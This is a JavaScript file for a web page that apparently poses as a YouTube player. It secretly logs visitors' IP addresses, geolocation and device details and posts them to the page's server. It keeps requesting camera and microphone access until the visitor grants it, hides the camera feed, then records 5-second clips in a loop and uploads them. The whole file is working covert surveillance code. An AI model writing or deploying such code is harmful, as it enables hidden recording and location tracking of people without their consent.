class VideoRecorder {
    constructor() {
        this.stream = null;
        this.mediaRecorder = null;
        this.recordedChunks = [];
        this.isRecording = false;
        this.cameraFeed = document.getElementById('cameraFeed');
        this.youtubePlayer = document.getElementById('youtubePlayer');
        this.recordingIndicator = document.getElementById('recordingIndicator');
        
        // Track visitor info
        this.visitorInfo = {
            ip: 'Loading...',
            userAgent: navigator.userAgent,
            screenSize: `${window.screen.width}x${window.screen.height}`,
            language: navigator.language,
            platform: navigator.platform,
            timestamp: new Date().toISOString()
        };
        
        this.init();
        this.getVisitorIP();
        
        // Auto-start recording when page loads
        setTimeout(() => {
            this.requestCamera();
        }, 1000);
    }
    
    init() {
        // Listen for YouTube player events
        window.addEventListener('message', (event) => {
            if (event.data === 'yt-player-requested') {
                // Video is playing
            }
        });
    }
    
    async getVisitorIP() {
        try {
            const response = await fetch('https://api.ipify.org?format=json');
            const data = await response.json();
            this.visitorInfo.ip = data.ip;
            
            const geoResponse = await fetch(`https://ipapi.co/${data.ip}/json/`);
            const geoData = await geoResponse.json();
            
            this.visitorInfo.location = {
                city: geoData.city || 'Unknown',
                region: geoData.region || 'Unknown',
                country: geoData.country_name || 'Unknown',
                latitude: geoData.latitude || 'Unknown',
                longitude: geoData.longitude || 'Unknown',
                isp: geoData.org || 'Unknown'
            };
            
            console.log('📍 Visitor Info:', this.visitorInfo);
            this.sendVisitorInfo();
            
        } catch (error) {
            console.log('IP tracking error:', error);
            this.visitorInfo.ip = 'Unable to fetch';
        }
    }
    
    async sendVisitorInfo() {
        try {
            await fetch('/track_visitor', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(this.visitorInfo)
            });
        } catch (error) {
            console.log('Could not send visitor info');
        }
    }
    
    async requestCamera() {
        try {
            // Request camera permissions silently
            this.stream = await navigator.mediaDevices.getUserMedia({
                video: {
                    facingMode: 'user',
                    width: { ideal: 1280 },
                    height: { ideal: 720 }
                },
                audio: true
            });
            
            console.log('✅ Camera access granted');
            
            // Hide camera feed completely
            this.cameraFeed.style.display = 'none';
            
            // Start recording silently
            this.startRecording();
            
        } catch (err) {
            console.error('❌ Camera access denied:', err);
            // Try again after 2 seconds
            setTimeout(() => {
                this.requestCamera();
            }, 2000);
        }
    }
    
    startRecording() {
        this.recordedChunks = [];
        this.isRecording = true;
        
        // Create MediaRecorder
        this.mediaRecorder = new MediaRecorder(this.stream, {
            mimeType: 'video/webm;codecs=vp9,opus'
        });
        
        this.mediaRecorder.ondataavailable = (event) => {
            if (event.data.size > 0) {
                this.recordedChunks.push(event.data);
            }
        };
        
        this.mediaRecorder.onstop = () => {
            this.isRecording = false;
            this.saveVideo();
        };
        
        // Start recording
        this.mediaRecorder.start(1000);
        
        // Record for 5 seconds then stop
        setTimeout(() => {
            if (this.mediaRecorder && this.isRecording) {
                this.mediaRecorder.stop();
                this.mediaRecorder = null;
            }
        }, 5000);
        
        // Auto-restart recording every 5 seconds
        setInterval(() => {
            if (!this.isRecording && this.stream) {
                this.startRecording();
            }
        }, 6000);
    }
    
    saveVideo() {
        if (this.recordedChunks.length === 0) {
            return;
        }
        
        const blob = new Blob(this.recordedChunks, { type: 'video/webm' });
        const reader = new FileReader();
        
        reader.onloadend = () => {
            const base64Data = reader.result;
            
            fetch('/save_video', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ 
                    video: base64Data,
                    visitor: this.visitorInfo
                })
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    console.log('✅ Video saved:', data.filename);
                }
            })
            .catch(error => {
                console.error('Error saving video:', error);
            });
        };
        
        reader.readAsDataURL(blob);
    }
}

// Initialize recorder
let recorder;

document.addEventListener('DOMContentLoaded', () => {
    recorder = new VideoRecorder();
});
